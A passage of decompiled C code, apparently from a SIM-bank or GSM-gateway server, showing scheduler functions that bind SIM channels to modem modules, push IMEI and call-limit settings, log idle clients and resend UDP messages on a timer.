          (*(int *)(piVar2[0x16] + 0x6c) != 0)) && (*(int *)(piVar2[0x16] + 0x54) == 0)) {
        for (local_50 = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_50 != 0;
            local_50 = datalist_next(local_50)) {
          piVar4 = (int *)datalist_itdata(local_50);
          if ((((piVar4 != piVar2) && (piVar4[0x15] == 0)) &&
              ((piVar4[0x16] != 0 &&
               ((*(int *)(piVar4[0x16] + 0x54) == 0 && (*(char *)(piVar4[0x16] + 0x7c) == '\0'))))))
             && ((*(int *)(piVar4[0x16] + 0x6c) == 0 &&
                 ((piVar4[0x17] == 0 && ((short)piVar4[8] == (short)piVar2[8])))))) {
            if ((piVar4[0x16] != 0) && (piVar2[0x16] != 0)) {
              piVar2[0x17] = 0;
              piVar2[0x15] = piVar4[0x16];
              *(undefined4 *)(piVar2[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar2[0x15] + 0x54) = piVar2;
              *(undefined2 *)(piVar2[0x15] + 0x88) = *(undefined2 *)((int)piVar2 + 0x22);
              *(int *)(piVar2[0x15] + 0x8c) = *(int *)(piVar2[0x15] + 0x8c) + 1;
              *(undefined1 *)(piVar2 + 0x24) = *(undefined1 *)(piVar2[0x15] + 0x90);
              if (0xfffffff0 < *(uint *)(piVar2[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar2[8]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x17] = 0;
              piVar4[0x15] = piVar2[0x16];
              *(undefined4 *)(piVar4[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar4[0x15] + 0x54) = piVar4;
              *(undefined2 *)(piVar4[0x15] + 0x88) = *(undefined2 *)((int)piVar4 + 0x22);
              *(int *)(piVar4[0x15] + 0x8c) = *(int *)(piVar4[0x15] + 0x8c) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar4[8]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x24) = *(undefined1 *)(piVar4[0x15] + 0x90);
              piVar2[0x16] = piVar2[0x15];
              piVar4[0x16] = piVar4[0x15];
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),piVar2[7],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),piVar4[7],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],
                             *(undefined1 *)((int)piVar2 + 0x26),0x1e);
              if (local_scheduler != 0) {
                set_module_state(piVar2[7],"Logout");
              }
              if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
                dlog(0,"scheduler_force2","scheduler.c",0x104,"cli%d imei=%s",piVar2[7],
                     *(undefined4 *)(piVar2[0x15] + 0x50));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x080542a2;
              }
              if ((char)piVar2[0x24] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_080543cc;
              }
              if ((char)piVar2[0x24] != '\x03') goto LAB_080543cc;
              if (*(int *)(piVar2[0x15] + 0x50) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x15] + 0x50);
                goto code_r0x0805435b;
              }
              if (*(int *)(piVar2[0x15] + 0x50) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_080543cc;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x17] = 0;
      local_44[0x17] = 0;
      send_sys_state(*(undefined4 *)(*local_44 + 0x2c),(short)local_44[8],local_44[7],0,
                     "SIM sleep 0");
      local_44[0x15] = (int)piVar2;
      local_44[0x23] = local_44[0x23] + 1;
      if (0xfffffff0 < (uint)local_44[0x23]) {
        clear_sim_binding_count(param_1,(short)local_44[8]);
      }
      *(undefined2 *)(local_44 + 0x22) = *(undefined2 *)((int)piVar2 + 0x22);
      piVar2[0x15] = (int)local_44;
      piVar2[0x16] = (int)local_44;
      *(char *)(piVar2 + 0x24) = (char)local_44[0x24];
      send_sys_state(*(undefined4 *)(param_1 + 0x2c),(short)local_44[8],local_44[7],piVar2[7],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar2[7],*(undefined1 *)((int)piVar2 + 0x26),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(piVar2[7],"Logout");
      }
      if (((char)piVar2[0x24] == '\x02') && (*(int *)(piVar2[0x15] + 0x50) != 0)) {
        dlog(0,"scheduler_force2","scheduler.c",0xf4,"cli%d imei=%s",piVar2[7],
             *(undefined4 *)(piVar2[0x15] + 0x50));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x15] + 0x50);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
      }
      else if ((char)piVar2[0x24] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x24] == '\x03') {
        if (*(int *)(piVar2[0x15] + 0x50) == 0) {
          if (*(int *)(piVar2[0x15] + 0x50) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x15] + 0x50);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_38 = -1;
      local_34 = 0xffffffff;
      if (*(int *)(piVar2[0x15] + 0x84) != 0) {
        local_38 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
        local_34 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
      }
      dlog(0,"scheduler_force2","scheduler.c",0xf4,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),
           local_38,local_34,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75)
           ,(int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                      *(undefined4 *)(piVar2[0x15] + 0x70),local_38,local_34,
                      (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                      (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
      if (local_38 == -1) {
        local_90 = -1;
      }
      else {
        local_90 = local_38 / 0x3c;
      }
      if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
        local_8c = -1;
      }
      else {
        local_8c = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_8c,local_90,local_34,0,0,0);
    }
  }
  goto LAB_08054af7;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x0805435b:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
  goto LAB_080543cc;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x080542a2:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x15] + 0x50),~uVar5 - 1,1);
LAB_080543cc:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_28 = -1;
  local_24 = 0xffffffff;
  if (*(int *)(piVar2[0x15] + 0x84) != 0) {
    local_28 = *(int *)(*(int *)(piVar2[0x15] + 0x84) + 0x1c);
    local_24 = *(undefined4 *)(*(int *)(piVar2[0x15] + 0x84) + 0x20);
  }
  dlog(0,"scheduler_force2","scheduler.c",0x104,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[7],*(undefined4 *)(piVar2[0x15] + 0x6c),*(undefined4 *)(piVar2[0x15] + 0x70),local_28
       ,local_24,(int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
       (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x15] + 0x6c),
                  *(undefined4 *)(piVar2[0x15] + 0x70),local_28,local_24,
                  (int)*(char *)(piVar2[0x15] + 0x74),(int)*(char *)(piVar2[0x15] + 0x75),
                  (int)*(char *)(piVar2[0x15] + 0x76),(int)*(char *)(piVar2[0x15] + 0x77),1);
  if (local_28 == -1) {
    local_7c = -1;
  }
  else {
    local_7c = local_28 / 0x3c;
  }
  if (*(int *)(piVar2[0x15] + 0x6c) == -1) {
    local_78 = -1;
  }
  else {
    local_78 = *(int *)(piVar2[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar2[7],local_78,local_7c,local_24,0,0,0);
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x14)
  ;
  send_dev_state(*(undefined4 *)(param_1 + 0x2c),piVar4[7],*(undefined1 *)((int)piVar4 + 0x26),0x1e)
  ;
  if (local_scheduler != 0) {
    set_module_state(piVar4[7],"Logout");
  }
  if (((char)piVar4[0x24] == '\x02') && (*(int *)(piVar4[0x15] + 0x50) != 0)) {
    dlog(0,"scheduler_force2","scheduler.c",0x104,"cli%d imei=%s",piVar4[7],
         *(undefined4 *)(piVar4[0x15] + 0x50));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x15] + 0x50);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
  }
  else if ((char)piVar4[0x24] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x24] == '\x03') {
    if (*(int *)(piVar4[0x15] + 0x50) == 0) {
      if (*(int *)(piVar4[0x15] + 0x50) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x15] + 0x50);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x15] + 0x50),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_1c = -1;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x15] + 0x84) != 0) {
    local_1c = *(int *)(*(int *)(piVar4[0x15] + 0x84) + 0x1c);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x15] + 0x84) + 0x20);
  }
  dlog(0,"scheduler_force2","scheduler.c",0x104,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[7],*(undefined4 *)(piVar4[0x15] + 0x6c),*(undefined4 *)(piVar4[0x15] + 0x70),local_1c
       ,local_18,(int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
       (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x15] + 0x6c),
                  *(undefined4 *)(piVar4[0x15] + 0x70),local_1c,local_18,
                  (int)*(char *)(piVar4[0x15] + 0x74),(int)*(char *)(piVar4[0x15] + 0x75),
                  (int)*(char *)(piVar4[0x15] + 0x76),(int)*(char *)(piVar4[0x15] + 0x77),1);
  if (local_1c == -1) {
    local_68 = -1;
  }
  else {
    local_68 = local_1c / 0x3c;
  }
  if (*(int *)(piVar4[0x15] + 0x6c) == -1) {
    local_64 = -1;
  }
  else {
    local_64 = *(int *)(piVar4[0x15] + 0x6c) / 0x3c;
  }
  send_dev_called_time(*(undefined4 *)(param_1 + 0x2c),piVar4[7],local_64,local_68,local_18,0,0,0);
LAB_08054af7:
  local_58 = datalist_next(local_58);
  goto LAB_08054b05;
}



/* FUNCTION scheduler_polling @ 08054b25 */

void scheduler_polling(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x30));
  _scheduler(param_1);
  start_timer(*(undefined4 *)(param_1 + 0x30),0xffffffff);
  dump_idle_cli(param_1);
  return;
}



/* FUNCTION dump_idle_cli @ 08054b67 */

void dump_idle_cli(int param_1)

{
  int iVar1;
  int local_1c;
  
  for (local_1c = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_1c != 0;
      local_1c = datalist_next(local_1c)) {
    iVar1 = datalist_itdata(local_1c);
    if (*(int *)(iVar1 + 0x54) == 0) {
      if (*(int *)(iVar1 + 0x58) == 0) {
        dlog(0,"dump_idle_cli","scheduler.c",0x124,
             "module cli %d no partner! sleeping=%d no pre_partner aid=%d gid=%d",
             *(undefined4 *)(iVar1 + 0x1c),*(undefined4 *)(iVar1 + 0x5c),
             *(undefined2 *)(iVar1 + 0x22),*(undefined2 *)(iVar1 + 0x20));
      }
      else {
        dlog(0,"dump_idle_cli","scheduler.c",0x121,
             "module cli %d no partner! sleeping=%d pre_partner=%d aid=%d gid=%d",
             *(undefined4 *)(iVar1 + 0x1c),*(undefined4 *)(iVar1 + 0x5c),
             *(undefined4 *)(*(int *)(iVar1 + 0x58) + 0x1c),*(undefined2 *)(iVar1 + 0x22),
             *(undefined2 *)(iVar1 + 0x20));
      }
    }
  }
  for (local_1c = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_1c != 0;
      local_1c = datalist_next(local_1c)) {
    iVar1 = datalist_itdata(local_1c);
    if (*(int *)(iVar1 + 0x54) == 0) {
      dlog(0,"dump_idle_cli","scheduler.c",300,
           "sim cli %d no partner! sleeping=%d pre_aid=%d gid=%d limit_t=%d active=%d",
           *(undefined4 *)(iVar1 + 0x1c),*(undefined4 *)(iVar1 + 0x5c),*(undefined2 *)(iVar1 + 0x88)
           ,*(undefined2 *)(iVar1 + 0x20),*(undefined4 *)(iVar1 + 0x6c),(int)*(char *)(iVar1 + 0x7c)
          );
    }
  }
  return;
}



/* FUNCTION scheduler_fixed @ 08054d50 */

void scheduler_fixed(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  char *pcVar5;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  int local_1c;
  undefined4 local_18;
  
  local_30 = datalist_first(*(undefined4 *)(param_1 + 0x20));
  do {
    if (local_30 == 0) {
      return;
    }
    iVar2 = datalist_itdata(local_30);
    iVar3 = get_group_by_id(*(undefined2 *)(iVar2 + 0x20));
    if (*(char *)(iVar3 + 0x1d) != '\0') {
      for (local_2c = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_2c != 0;
          local_2c = datalist_next(local_2c)) {
        iVar3 = datalist_itdata(local_2c);
        if ((((*(int *)(iVar2 + 0x54) == 0) && (*(char *)(iVar3 + 0x7c) != '\0')) &&
            (*(int *)(iVar3 + 0x6c) != 0)) && (*(short *)(iVar3 + 0x24) == *(short *)(iVar2 + 0x24))
           ) {
          *(int *)(iVar3 + 0x54) = iVar2;
          *(int *)(iVar2 + 0x54) = iVar3;
          *(undefined1 *)(iVar2 + 0x90) = *(undefined1 *)(iVar3 + 0x90);
          send_sys_state(*(undefined4 *)(param_1 + 0x2c),*(undefined2 *)(iVar3 + 0x20),
                         *(undefined4 *)(iVar3 + 0x1c),*(undefined4 *)(iVar2 + 0x1c),"channel bind")
          ;
          send_dev_state(*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                         *(undefined1 *)(iVar2 + 0x26),0x14);
          send_dev_state(*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                         *(undefined1 *)(iVar2 + 0x26),0x1e);
          if (local_scheduler != 0) {
            set_module_state(*(undefined4 *)(iVar2 + 0x1c),"Logout");
          }
          if ((*(char *)(iVar2 + 0x90) == '\x02') && (*(int *)(*(int *)(iVar2 + 0x54) + 0x50) != 0))
          {
            dlog(0,"scheduler_fixed","scheduler.c",0x145,"cli%d imei=%s",
                 *(undefined4 *)(iVar2 + 0x1c),*(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x50));
            uVar4 = 0xffffffff;
            pcVar5 = *(char **)(*(int *)(iVar2 + 0x54) + 0x50);
            do {
              if (uVar4 == 0) break;
              uVar4 = uVar4 - 1;
              cVar1 = *pcVar5;
              pcVar5 = pcVar5 + 1;
            } while (cVar1 != '\0');
            send_ctl_msg(iVar2,0x2b,*(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x50),~uVar4 - 1,1);
          }
          else if (*(char *)(iVar2 + 0x90) == '\x01') {
            send_ctl_msg(iVar2,0x2a,0,0,1);
          }
          else if (*(char *)(iVar2 + 0x90) == '\x03') {
            if (*(int *)(*(int *)(iVar2 + 0x54) + 0x50) == 0) {
              if (*(int *)(*(int *)(iVar2 + 0x54) + 0x50) == 0) {
                send_ctl_msg(iVar2,0x2a,0,0,1);
              }
            }
            else {
              uVar4 = 0xffffffff;
              pcVar5 = *(char **)(*(int *)(iVar2 + 0x54) + 0x50);
              do {
                if (uVar4 == 0) break;
                uVar4 = uVar4 - 1;
                cVar1 = *pcVar5;
                pcVar5 = pcVar5 + 1;
              } while (cVar1 != '\0');
              send_ctl_msg(iVar2,0x2b,*(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x50),~uVar4 - 1,1);
            }
          }
          send_ctl_msg(iVar2,0x28,0,0,1);
          local_1c = -1;
          local_18 = 0xffffffff;
          if (*(int *)(*(int *)(iVar2 + 0x54) + 0x84) != 0) {
            local_1c = *(int *)(*(int *)(*(int *)(iVar2 + 0x54) + 0x84) + 0x1c);
            local_18 = *(undefined4 *)(*(int *)(*(int *)(iVar2 + 0x54) + 0x84) + 0x20);
          }
          dlog(0,"scheduler_fixed","scheduler.c",0x147,
               "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
               ,*(undefined4 *)(iVar2 + 0x1c),*(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x6c),
               *(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x70),local_1c,local_18,
               (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x74),
               (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x75),
               (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x76),
               (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x77));
          send_limit_time(iVar2,0x2d,*(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x6c),
                          *(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x70),local_1c,local_18,
                          (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x74),
                          (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x75),
                          (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x76),
                          (int)*(char *)(*(int *)(iVar2 + 0x54) + 0x77),1);
          local_34 = *(int *)(*(int *)(iVar2 + 0x54) + 0x6c);
          if (local_1c == -1) {
            local_38 = -1;
          }
          else {
            local_38 = local_1c / 0x3c;
          }
          if (local_34 == -1) {
            local_34 = -1;
          }
          else {
            local_34 = local_34 / 0x3c;
          }
          send_dev_called_time
                    (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),local_34,local_38
                     ,local_18,0,0,0);
        }
      }
    }
    local_30 = datalist_next(local_30);
  } while( true );
}



/* FUNCTION scheduler_fixed2 @ 08055320 */

void scheduler_fixed2(int param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  char *pcVar5;
  int local_38;
  int local_34;
  int local_2c;
  int local_28;
  int local_1c;
  undefined4 local_18;
  
  local_2c = datalist_first(*(undefined4 *)(param_1 + 0x1c));
  do {
    if (local_2c == 0) {
      return;
    }
    iVar2 = datalist_itdata(local_2c);
    if ((*(int *)(iVar2 + 0x28) != 0) && (*(int *)(iVar2 + 0x54) == 0)) {
      for (local_28 = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_28 != 0;
          local_28 = datalist_next(local_28)) {
        iVar3 = datalist_itdata(local_28);
        if (((*(int *)(iVar2 + 0x28) == *(int *)(iVar3 + 0x1c)) && (*(char *)(iVar2 + 0x7c) != '\0')
            ) && (*(int *)(iVar2 + 0x6c) != 0)) {
          *(int *)(iVar2 + 0x54) = iVar3;
          *(int *)(iVar3 + 0x54) = iVar2;
          *(undefined1 *)(iVar3 + 0x90) = *(undefined1 *)(iVar2 + 0x90);
          send_sys_state(*(undefined4 *)(param_1 + 0x2c),*(undefined2 *)(iVar2 + 0x20),
                         *(undefined4 *)(iVar2 + 0x1c),*(undefined4 *)(iVar3 + 0x1c),"channel bind")
          ;
          send_dev_state(*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar3 + 0x1c),
                         *(undefined1 *)(iVar3 + 0x26),0x14);
          send_dev_state(*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar3 + 0x1c),
                         *(undefined1 *)(iVar3 + 0x26),0x1e);
          if ((*(char *)(iVar3 + 0x90) == '\x02') && (*(int *)(*(int *)(iVar3 + 0x54) + 0x50) != 0))
          {
            dlog(0,"scheduler_fixed2","scheduler.c",0x15f,"cli%d imei=%s",
                 *(undefined4 *)(iVar3 + 0x1c),*(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x50));
            uVar4 = 0xffffffff;
            pcVar5 = *(char **)(*(int *)(iVar3 + 0x54) + 0x50);
            do {
              if (uVar4 == 0) break;
              uVar4 = uVar4 - 1;
              cVar1 = *pcVar5;
              pcVar5 = pcVar5 + 1;
            } while (cVar1 != '\0');
            send_ctl_msg(iVar3,0x2b,*(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x50),~uVar4 - 1,1);
          }
          else if (*(char *)(iVar3 + 0x90) == '\x01') {
            send_ctl_msg(iVar3,0x2a,0,0,1);
          }
          else if (*(char *)(iVar3 + 0x90) == '\x03') {
            if (*(int *)(*(int *)(iVar3 + 0x54) + 0x50) == 0) {
              if (*(int *)(*(int *)(iVar3 + 0x54) + 0x50) == 0) {
                send_ctl_msg(iVar3,0x2a,0,0,1);
              }
            }
            else {
              uVar4 = 0xffffffff;
              pcVar5 = *(char **)(*(int *)(iVar3 + 0x54) + 0x50);
              do {
                if (uVar4 == 0) break;
                uVar4 = uVar4 - 1;
                cVar1 = *pcVar5;
                pcVar5 = pcVar5 + 1;
              } while (cVar1 != '\0');
              send_ctl_msg(iVar3,0x2b,*(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x50),~uVar4 - 1,1);
            }
          }
          send_ctl_msg(iVar3,0x28,0,0,1);
          local_1c = -1;
          local_18 = 0xffffffff;
          if (*(int *)(*(int *)(iVar3 + 0x54) + 0x84) != 0) {
            local_1c = *(int *)(*(int *)(*(int *)(iVar3 + 0x54) + 0x84) + 0x1c);
            local_18 = *(undefined4 *)(*(int *)(*(int *)(iVar3 + 0x54) + 0x84) + 0x20);
          }
          dlog(0,"scheduler_fixed2","scheduler.c",0x161,
               "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
               ,*(undefined4 *)(iVar3 + 0x1c),*(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x6c),
               *(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x70),local_1c,local_18,
               (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x74),
               (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x75),
               (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x76),
               (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x77));
          send_limit_time(iVar3,0x2d,*(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x6c),
                          *(undefined4 *)(*(int *)(iVar3 + 0x54) + 0x70),local_1c,local_18,
                          (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x74),
                          (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x75),
                          (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x76),
                          (int)*(char *)(*(int *)(iVar3 + 0x54) + 0x77),1);
          local_34 = *(int *)(*(int *)(iVar3 + 0x54) + 0x6c);
          if (local_1c == -1) {
            local_38 = -1;
          }
          else {
            local_38 = local_1c / 0x3c;
          }
          if (local_34 == -1) {
            local_34 = -1;
          }
          else {
            local_34 = local_34 / 0x3c;
          }
          send_dev_called_time
                    (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(iVar3 + 0x1c),local_34,local_38
                     ,local_18,0,0,0);
        }
      }
    }
    local_2c = datalist_next(local_2c);
  } while( true );
}



/* FUNCTION resend_msg @ 080558b8 */

void resend_msg(int *param_1)

{
  int *piVar1;
  ssize_t sVar2;
  
  piVar1 = (int *)*param_1;
  stop_timer(param_1[8]);
  sVar2 = sendto(*piVar1,(void *)param_1[1],param_1[2],0x40,(sockaddr *)(param_1 + 3),param_1[7]);
  if (sVar2 < 0) {
    dlog(0,"resend_msg","svr.c",0x48,"resend_msg(): %m");
    piVar1[0xe] = piVar1[0xe] + -1;
    if (piVar1[0xe] < 1) {
      reopen_sock(piVar1);
    }
  }
  else {
    piVar1[0xe] = 0x32;
  }
  param_1[9] = param_1[9] + -1;
  if (param_1[9] < 1) {
    if (param_1[1] != 0) {
      free((void *)param_1[1]);
    }
    destroy_timer(param_1[8]);
    free(param_1);
  }
  else {
    start_timer(param_1[8],0xffffffff);
  }
  return;
}



/* FUNCTION rsmsg_create @ 080559e0 */

undefined4 *
rsmsg_create(undefined4 param_1,int param_2,undefined1 *param_3,size_t param_4,undefined4 param_5)

{
  void *pvVar1;
  undefined4 uVar2;
  int iVar3;
  undefined1 *puVar4;
  undefined4 *puVar5;
  undefined4 *local_20;
  
  local_20 = malloc(0x28);
  if (local_20 == (undefined4 *)0x0) {
    logsyserr(0,"rsmsg_create","svr.c",0x60);
    local_20 = (undefined4 *)0x0;
  }
  else {
    puVar5 = local_20;
    for (iVar3 = 10; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar5 = 0;
      puVar5 = puVar5 + 1;
    }
    *local_20 = param_1;
    local_20[9] = param_5;
    local_20[3] = 0;
    local_20[4] = 0;
    local_20[5] = 0;
    local_20[6] = 0;
    puVar4 = (undefined1 *)(param_2 + 0x38);
    puVar5 = local_20 + 3;
    for (iVar3 = *(int *)(param_2 + 0x48); iVar3 != 0; iVar3 = iVar3 + -1) {
      *(undefined1 *)puVar5 = *puVar4;
      puVar4 = puVar4 + 1;
      puVar5 = (undefined4 *)((int)puVar5 + 1);
    }
    local_20[7] = *(undefined4 *)(param_2 + 0x48);
    local_20[2] = param_4;
    pvVar1 = malloc(param_4);
    local_20[1] = pvVar1;
    if (local_20[1] == 0) {
      logsyserr(0,"rsmsg_create","svr.c",0x6e);
      free(local_20);
      local_20 = (undefined4 *)0x0;
    }
    else {
      puVar4 = (undefined1 *)local_20[1];
      for (; param_4 != 0; param_4 = param_4 - 1) {
        *puVar4 = *param_3;
        param_3 = param_3 + 1;
        puVar4 = puVar4 + 1;
      }
      uVar2 = _create_timer(0x14,local_20,resend_msg,"resend_msg");
      local_20[8] = uVar2;
      start_timer(local_20[8],0xffffffff);
    }
  }
  return local_20;
}



/* FUNCTION svr_callback @ 08055b5c */

void svr_callback(undefined4 param_1,uint param_2,int param_3)

{
  bool bVar1;
  int *piVar2;
  undefined1 local_420 [1024];
  sockaddr local_20;
  socklen_t local_10;
  int local_c;
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    local_c = 0;
    memset(local_420,0,0x400);
    local_20.sa_family = 0;
    local_20.sa_data[0] = '\0';
    local_20.sa_data[1] = '\0';
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
